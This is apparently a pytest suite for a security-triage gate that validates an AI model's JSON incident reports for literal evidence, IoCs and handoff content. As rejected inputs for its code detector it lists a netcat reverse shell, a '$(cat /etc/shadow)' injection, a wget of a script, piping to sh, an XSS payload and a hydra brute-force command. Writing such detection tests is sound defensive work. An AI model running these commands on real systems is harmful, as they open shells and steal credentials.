import json

import pytest

from soc_triage.guardiao import portao
from soc_triage.guardiao.portao import (
    conferir,
    contar_frases,
    formatar_argumento,
    parece_codigo,
    segmentos_da_resposta,
)


def _conferir(relato, recorte, chamadas, **opcoes):
    return conferir(json.dumps(relato, ensure_ascii=False), recorte, chamadas, **opcoes)


def _regras(relato, recorte, chamadas, **opcoes):
    return _conferir(relato, recorte, chamadas, **opcoes).regras


# --------------------------------------------------------------------------------------
# JSON e schema
# --------------------------------------------------------------------------------------


def test_relato_valido_passa(relato_v2, recorte_v2, chamadas_v2):
    resultado = _conferir(relato_v2, recorte_v2, chamadas_v2)
    assert resultado.aprovado, resultado.violacoes
    assert resultado.localizacao == {
        "e1": ("recorte.registro",),
        "e2": ("c1.contexto",),
        "e3": ("recorte.registro",),
    }


def test_relato_benigno_valido_passa(relato_benigno, recorte_v2, chamadas_v2):
    resultado = _conferir(relato_benigno, recorte_v2, chamadas_v2)
    assert resultado.aprovado, resultado.violacoes
    assert resultado.localizacao["e4"] == ("recorte.contexto",)


@pytest.mark.parametrize("wrapper", ["```json\n{}\n```", "{}\nPronto.", ""])
def test_json_impuro_reprova(relato_v2, recorte_v2, chamadas_v2, wrapper):
    texto = wrapper.replace("{}", json.dumps(relato_v2)) if wrapper else "não é json"
    resultado = conferir(texto, recorte_v2, chamadas_v2)
    assert not resultado.aprovado
    assert resultado.regras == {portao.JSON_INVALIDO}
    assert resultado.relato is None


def test_schema_invalido_reprova(relato_v2, recorte_v2, chamadas_v2):
    relato_v2["triage"]["verdict"] = "unknown"
    resultado = _conferir(relato_v2, recorte_v2, chamadas_v2)
    assert resultado.regras == {portao.SCHEMA_INVALIDO}


# --------------------------------------------------------------------------------------
# Evidência literal
# --------------------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("origem", "trecho"),
    [
        ("recorte", "Mudança aprovada CHG-42"),  # Contexto
        ("recorte", "Sinal: linux_auth.rajada_de_falhas_ssh"),  # declaração de Sinal
        ("recorte", "ssh2 <\\|tool_call>"),  # Registro como o modelo o vê, escapado
        ("c1", "falhas_de_senha:5"),  # campo calculado pela ferramenta
        ("c1", "2026-03-01T10:00:00Z"),  # string calculada
        ("c1", "message repeated 3 times"),  # linha de Registro devolvida
    ],
)
def test_evidencia_literal_passa(relato_v2, recorte_v2, chamadas_v2, origem, trecho):
    relato_v2["evidencia"][0] = {"id": "e1", "origem": origem, "trecho": trecho}
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == set()


@pytest.mark.parametrize(
    ("origem", "trecho"),
    [
        ("recorte", "Failed password for admin from 203.0.113.9"),  # inventado
        ("recorte", "failed password for root"),  # caixa diferente
        ("recorte", "ssh2 <|tool_call>"),  # token sem o escape que o modelo viu
        ("recorte", "<contexto>"),  # delimitador não é Evidência
        ("recorte", "Invalid user teste"),  # só está na resposta de c1
        ("c1", "Accepted password for root"),  # só está no Recorte
        ("c1", "falhas_de_senha: 5"),  # formato diferente do que o template mostra
        ("c1", "primeira:2026-03-01"),  # atravessa o delimitador de string
        ("c2", "falhas_de_senha:5"),  # está em c1, não em c2
    ],
)
def test_evidencia_fora_da_origem_reprova(relato_v2, recorte_v2, chamadas_v2, origem, trecho):
    relato_v2["evidencia"][0] = {"id": "e1", "origem": origem, "trecho": trecho}
    regras = _regras(relato_v2, recorte_v2, chamadas_v2)
    assert portao.EVIDENCIA_NAO_LITERAL in regras
    assert portao.FATO_SEM_EVIDENCIA in regras  # o passo 1 cita e1


def test_evidencia_de_chamada_inexistente_reprova(relato_v2, recorte_v2, chamadas_v2):
    relato_v2["evidencia"][1]["origem"] = "c9"
    regras = _regras(relato_v2, recorte_v2, chamadas_v2)
    assert portao.EVIDENCIA_DE_CHAMADA_INEXISTENTE in regras


def test_evidencia_de_chamada_invalida_reprova(
    relato_v2, recorte_v2, chamadas_v2, chamada_invalida
):
    relato_v2["evidencia"][1] = {"id": "e2", "origem": "c3", "trecho": "falta o argumento"}
    regras = _regras(relato_v2, recorte_v2, (*chamadas_v2, chamada_invalida))
    assert portao.EVIDENCIA_DE_CHAMADA_INVALIDA in regras


def test_evidencia_com_id_repetido_reprova(relato_v2, recorte_v2, chamadas_v2):
    relato_v2["evidencia"][2]["id"] = "e1"
    regras = _regras(relato_v2, recorte_v2, chamadas_v2)
    assert portao.EVIDENCIA_ID_REPETIDO in regras


def test_resposta_renderizada_como_no_template_do_gemma(chamadas_v2):
    textos = [s.texto for s in segmentos_da_resposta("c1", chamadas_v2[0])]
    assert textos[0].startswith("contexto:{avisos_de_usuario_invalido:1,conexoes:3,")
    assert "2026-03-01T10:00:00Z" in textos
    assert all(portao.ASPAS_GEMMA4 not in texto for texto in textos)
    assert formatar_argumento({"b": [1, "x"], "A": None, "c": True}) == (
        '{A:null,b:[1,<|"|>x<|"|>],c:true}'
    )


def test_chamada_invalida_nao_tem_texto(chamada_invalida):
    assert segmentos_da_resposta("c3", chamada_invalida) == []


# --------------------------------------------------------------------------------------
# IoCs
# --------------------------------------------------------------------------------------


def test_ioc_literal_sem_caixa_passa(relato_v2, recorte_v2, chamadas_v2):
    relato_v2["normalized_event"]["iocs"] = ["203.0.113.9", "SSHD[101]", "teste"]
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == set()  # "teste" só vem de c1


@pytest.mark.parametrize("campo", ["iocs", "src_ip", "dst_ip"])
def test_ioc_inventado_reprova(relato_v2, recorte_v2, chamadas_v2, campo):
    valor = "198.51.100.77"
    relato_v2["normalized_event"][campo] = [valor] if campo == "iocs" else valor
    assert portao.IOC_NAO_LITERAL in _regras(relato_v2, recorte_v2, chamadas_v2)


# --------------------------------------------------------------------------------------
# Cadeia de evidências
# --------------------------------------------------------------------------------------


@pytest.mark.parametrize("ref", ["c1", "e9"])
def test_fato_que_nao_cita_evidencia_existente_reprova(relato_v2, recorte_v2, chamadas_v2, ref):
    relato_v2["cadeia_de_evidencias"][0]["ref"] = ref
    regras = _regras(relato_v2, recorte_v2, chamadas_v2)
    assert portao.FATO_SEM_EVIDENCIA in regras


def test_ausencia_sobre_chamada_vazia_passa(relato_v2, recorte_v2, chamadas_v2):
    assert chamadas_v2[1].linhas_encontradas == 0
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == set()


@pytest.mark.parametrize("ref", ["c1", "c3", "c9", "e1"])
def test_ausencia_sem_chamada_vazia_reprova(
    relato_v2, recorte_v2, chamadas_v2, chamada_invalida, ref
):
    # c1 devolveu linhas, c3 é inválida, c9 não existe e e1 é Evidência, não chamada.
    relato_v2["cadeia_de_evidencias"][2]["ref"] = ref
    regras = _regras(relato_v2, recorte_v2, (*chamadas_v2, chamada_invalida))
    assert portao.AUSENCIA_SEM_CHAMADA_VAZIA in regras


@pytest.mark.parametrize(
    ("ref", "passa"), [("e2", True), ("c1", True), ("e9", False), ("c9", False)]
)
def test_inferencia_cita_referencia_que_existe(relato_v2, recorte_v2, chamadas_v2, ref, passa):
    relato_v2["cadeia_de_evidencias"][-1]["ref"] = ref
    regras = _regras(relato_v2, recorte_v2, chamadas_v2)
    assert (portao.REFERENCIA_INEXISTENTE not in regras) is passa


def test_benigno_so_com_ausencia_reprova(relato_benigno, recorte_v2, chamadas_v2):
    relato_benigno["cadeia_de_evidencias"] = [
        {"tipo": "fato", "afirmacao": "A origem somou 5 falhas de senha.", "ref": "e2"},
        {
            "tipo": "ausencia",
            "afirmacao": "A conta operador não abriu sessão.",
            "ref": "c2",
            "veredito": "expected_admin",
        },
    ]
    assert _regras(relato_benigno, recorte_v2, chamadas_v2) == set()  # o fato e2 sustenta
    relato_benigno["cadeia_de_evidencias"][0] = {
        "tipo": "inferencia",
        "afirmacao": "A origem somou 5 falhas de senha.",
        "ref": "e2",
    }
    assert _regras(relato_benigno, recorte_v2, chamadas_v2) == {portao.BENIGNO_SO_COM_AUSENCIA}


def test_ausencia_sustenta_alerta_junto_de_fato(relato_v2, recorte_v2, chamadas_v2):
    # A regra da ausência sozinha só vale para Veredito não-Alerta.
    relato_v2["cadeia_de_evidencias"] = [
        {"tipo": "fato", "afirmacao": "A origem somou 5 falhas.", "ref": "e2"},
        {
            "tipo": "ausencia",
            "afirmacao": "Nenhuma sessão de operador.",
            "ref": "c2",
            "veredito": "malicious",
        },
    ]
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == set()


def test_evidencia_de_busca_vazia_nao_sustenta_benigno(relato_benigno, recorte_v2, chamadas_v2):
    relato_benigno["evidencia"].append({"id": "e5", "origem": "c2", "trecho": "aceites:0"})
    relato_benigno["cadeia_de_evidencias"][1] = {
        "tipo": "fato",
        "afirmacao": "A conta operador não teve aceites.",
        "ref": "e5",
    }
    regras = _regras(relato_benigno, recorte_v2, chamadas_v2)
    assert regras == {portao.EVIDENCIA_VAZIA_EM_BENIGNO}


def test_benigno_sustentado_so_por_busca_vazia_reprova(relato_benigno, recorte_v2, chamadas_v2):
    relato_benigno["evidencia"] = [{"id": "e1", "origem": "c2", "trecho": "aceites:0"}]
    relato_benigno["cadeia_de_evidencias"] = [
        {"tipo": "fato", "afirmacao": "Sem aceites de operador.", "ref": "e1"},
        {
            "tipo": "inferencia",
            "afirmacao": "Nada indica acesso.",
            "ref": "c1",
            "veredito": "expected_admin",
        },
    ]
    relato_benigno["normalized_event"]["iocs"] = []
    regras = _regras(relato_benigno, recorte_v2, chamadas_v2)
    assert {portao.EVIDENCIA_VAZIA_EM_BENIGNO, portao.BENIGNO_SO_COM_AUSENCIA} <= regras


def test_evidencia_de_busca_vazia_vale_em_alerta(relato_v2, recorte_v2, chamadas_v2):
    relato_v2["evidencia"].append({"id": "e4", "origem": "c2", "trecho": "aceites:0"})
    relato_v2["cadeia_de_evidencias"][2] = {
        "tipo": "fato",
        "afirmacao": "A conta operador não teve aceites.",
        "ref": "e4",
    }
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == set()


def test_chamada_fora_da_cadeia_reprova(relato_v2, recorte_v2, chamadas_v2):
    relato_v2["cadeia_de_evidencias"].pop(2)  # o único passo que cita c2
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == {portao.CHAMADA_FORA_DA_CADEIA}


def test_chamada_citada_pela_origem_da_evidencia_passa(relato_v2, recorte_v2, chamadas_v2):
    # Nenhum passo cita c1 direto; o passo 2 cita e2, que veio de c1.
    assert all(passo["ref"] != "c1" for passo in relato_v2["cadeia_de_evidencias"])
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == set()


def test_chamada_invalida_feita_tambem_aparece_na_cadeia(
    relato_v2, recorte_v2, chamadas_v2, chamada_invalida
):
    chamadas = (*chamadas_v2, chamada_invalida)
    assert _regras(relato_v2, recorte_v2, chamadas) == {portao.CHAMADA_FORA_DA_CADEIA}
    relato_v2["cadeia_de_evidencias"][2] = {
        "tipo": "inferencia",
        "afirmacao": "A consulta c3 foi recusada e não informa nada.",
        "ref": "c3",
    }
    regras = _regras(relato_v2, recorte_v2, chamadas)
    assert regras == {portao.CHAMADA_FORA_DA_CADEIA}  # agora falta c2
    relato_v2["cadeia_de_evidencias"].insert(
        2, {"tipo": "ausencia", "afirmacao": "Sem sessão de operador.", "ref": "c2"}
    )
    assert _regras(relato_v2, recorte_v2, chamadas) == set()


def test_sem_chamadas_a_cadeia_so_cita_o_recorte(relato_v2, recorte_v2):
    relato_v2["evidencia"] = [relato_v2["evidencia"][0], relato_v2["evidencia"][2]]
    relato_v2["cadeia_de_evidencias"] = [
        {"tipo": "fato", "afirmacao": "Falha de senha de root.", "ref": "e1"},
        {
            "tipo": "fato",
            "afirmacao": "Senha de root aceita em seguida.",
            "ref": "e3",
            "veredito": "malicious",
        },
    ]
    relato_v2["hipotese_de_vulnerabilidade"]["evidencia"] = ["e1"]
    relato_v2["handoff"]["verificado"] = []
    assert _regras(relato_v2, recorte_v2, ()) == set()


def test_ultimo_passo_conclui_o_veredito(relato_v2, recorte_v2, chamadas_v2):
    del relato_v2["cadeia_de_evidencias"][-1]["veredito"]
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == {portao.CONCLUSAO_AUSENTE}
    relato_v2["cadeia_de_evidencias"][-1]["veredito"] = "suspicious"
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == {portao.CONCLUSAO_DIVERGENTE}


def test_so_o_ultimo_passo_traz_veredito(relato_v2, recorte_v2, chamadas_v2):
    relato_v2["cadeia_de_evidencias"][0]["veredito"] = "malicious"
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == {portao.CONCLUSAO_ANTES_DO_FIM}


# --------------------------------------------------------------------------------------
# Hipótese de vulnerabilidade
# --------------------------------------------------------------------------------------


def test_hipotese_cita_evidencia_que_existe(relato_v2, recorte_v2, chamadas_v2):
    relato_v2["hipotese_de_vulnerabilidade"]["evidencia"] = ["e2", "e7"]
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == {portao.HIPOTESE_SEM_EVIDENCIA}


def test_componente_e_cve_literais(relato_v2, recorte_v2, chamadas_v2):
    hipotese = relato_v2["hipotese_de_vulnerabilidade"]
    hipotese["componente"] = "OpenSSH 8.2"
    hipotese["cve"] = "CVE-2023-38408"
    regras = _regras(relato_v2, recorte_v2, chamadas_v2)
    assert regras == {portao.COMPONENTE_NAO_LITERAL, portao.CVE_NAO_LITERAL}


def test_cwe_so_e_conferida_com_a_lista_fechada(relato_v2, recorte_v2, chamadas_v2):
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == set()
    assert _regras(relato_v2, recorte_v2, chamadas_v2, cwes_permitidos={"CWE-307"}) == set()
    regras = _regras(relato_v2, recorte_v2, chamadas_v2, cwes_permitidos={"CWE-798"})
    assert regras == {portao.CWE_FORA_DA_LISTA}


# --------------------------------------------------------------------------------------
# Handoff
# --------------------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("texto", "frases"),
    [
        ("Uma frase só", 1),
        ("A origem 203.0.113.9 errou 5 vezes. Depois entrou.", 2),
        ("Um. Dois! Três? ", 3),
        ("Um. Dois. Três. Quatro.", 4),
    ],
)
def test_contar_frases(texto, frases):
    assert contar_frases(texto) == frases


def test_resumo_com_mais_de_3_frases_reprova(relato_v2, recorte_v2, chamadas_v2):
    relato_v2["handoff"]["resumo"] = "Falhas de senha. Aceite de root. Força bruta."
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == set()
    relato_v2["handoff"]["resumo"] += " Escalar."
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == {portao.HANDOFF_RESUMO_LONGO}


def test_verificado_cita_chamada_feita(relato_v2, recorte_v2, chamadas_v2):
    relato_v2["handoff"]["verificado"][0]["chamada"] = "c5"
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == {portao.HANDOFF_CHAMADA_INEXISTENTE}


@pytest.mark.parametrize(
    ("nome", "argumentos"),
    [
        ("apagar_logs", {"janela_s": 60}),
        ("sudo", {"usuario": "root", "janela_s": 60}),
        ("sessoes", {"janela_s": 60}),
        ("sessoes", {"usuario": "root", "janela_s": 10**6}),
        ("alertas_do_ip", {"ip": "não-é-ip", "janela_s": 60}),
        ("falhas_de_login", {"janela_s": 60}),
    ],
)
def test_proxima_consulta_fora_do_catalogo_reprova(
    relato_v2, recorte_v2, chamadas_v2, nome, argumentos
):
    relato_v2["handoff"]["proximas_consultas"] = [{"nome": nome, "argumentos": argumentos}]
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == {portao.HANDOFF_CONSULTA_INVALIDA}


@pytest.mark.parametrize(
    ("argumentos", "passa"),
    [
        ({"ip": "203.0.113.9", "janela_s": 3600}, True),
        ({"usuario": "teste", "janela_s": 3600}, True),  # conta vista só na resposta de c1
        ({"ip": "198.51.100.77", "janela_s": 3600}, False),
        ({"usuario": "admin", "janela_s": 3600}, False),
    ],
)
def test_argumento_de_consulta_literal(relato_v2, recorte_v2, chamadas_v2, argumentos, passa):
    relato_v2["handoff"]["proximas_consultas"] = [
        {"nome": "falhas_de_login", "argumentos": argumentos}
    ]
    regras = _regras(relato_v2, recorte_v2, chamadas_v2)
    assert (regras == set()) is passa
    if not passa:
        assert regras == {portao.HANDOFF_CONSULTA_NAO_LITERAL}


def test_hipotese_exige_criterio_e_validacao(relato_v2, recorte_v2, chamadas_v2):
    relato_v2["handoff"]["validacao_em_laboratorio"] = None
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == {portao.HANDOFF_HIPOTESE_INCOMPLETA}


def test_criterio_sem_hipotese_reprova(relato_benigno, recorte_v2, chamadas_v2):
    relato_benigno["handoff"]["criterio"] = "Confirma se houver nova falha."
    assert _regras(relato_benigno, recorte_v2, chamadas_v2) == {
        portao.HANDOFF_CRITERIO_SEM_HIPOTESE
    }


@pytest.mark.parametrize(
    "texto",
    [
        "Rodar `hydra -l root` contra o servidor.",
        "Validar com curl -X POST http://alvo/login em laboratório.",
        "Executar python3 -c 'import os' na réplica.",
        "Usar $(cat /etc/shadow) no campo de usuário.",
        "Baixar o script e rodar com | sh na réplica.",
        "Testar <script>alert(1)</script> no formulário.",
        "Rodar nc -e /bin/sh 192.0.2.1 4444.",
        "Rodar make && ./exploit na réplica.",
    ],
)
def test_handoff_com_codigo_reprova(relato_v2, recorte_v2, chamadas_v2, texto):
    assert parece_codigo(texto)
    relato_v2["handoff"]["validacao_em_laboratorio"] = texto
    assert _regras(relato_v2, recorte_v2, chamadas_v2) == {portao.HANDOFF_COM_CODIGO}


@pytest.mark.parametrize(
    "texto",
    [
        "O user-agent era curl/7.68 e o caminho tinha ../../etc/passwd.",
        "Numa réplica isolada, repetir falhas de senha e observar se o sshd bloqueia a origem.",
        "O sudo executou /bin/sh como root às 10:01.",
        "Conferir se a origem 203.0.113.9 aparece no firewall.",
    ],
)
def test_handoff_descritivo_passa(texto):
    assert not parece_codigo(texto)


def test_handoff_codigo_no_resumo_e_no_achado(relato_v2, recorte_v2, chamadas_v2):
    relato_v2["handoff"]["resumo"] = "Força bruta; ver `auth.log`."
    relato_v2["handoff"]["verificado"][0]["achado"] = "wget http://x/y.sh"
    resultado = _conferir(relato_v2, recorte_v2, chamadas_v2)
    assert [v.regra for v in resultado.violacoes] == [portao.HANDOFF_COM_CODIGO] * 2


# --------------------------------------------------------------------------------------
# Resultado
# --------------------------------------------------------------------------------------


def test_reporta_todas_as_violacoes(relato_v2, recorte_v2, chamadas_v2):
    relato_v2["evidencia"][0]["trecho"] = "inventado"
    relato_v2["cadeia_de_evidencias"][-1]["veredito"] = "benign"
    relato_v2["handoff"]["proximas_consultas"] = [{"nome": "x", "argumentos": {}}]
    resultado = _conferir(relato_v2, recorte_v2, chamadas_v2)
    assert not resultado.aprovado
    assert resultado.regras == {
        portao.EVIDENCIA_NAO_LITERAL,
        portao.FATO_SEM_EVIDENCIA,
        portao.CONCLUSAO_DIVERGENTE,
        portao.HANDOFF_CONSULTA_INVALIDA,
    }
    assert resultado.localizacao["e1"] == ()


def test_portao_e_deterministico(relato_v2, recorte_v2, chamadas_v2):
    texto = json.dumps(relato_v2)
    assert conferir(texto, recorte_v2, chamadas_v2) == conferir(texto, recorte_v2, chamadas_v2)
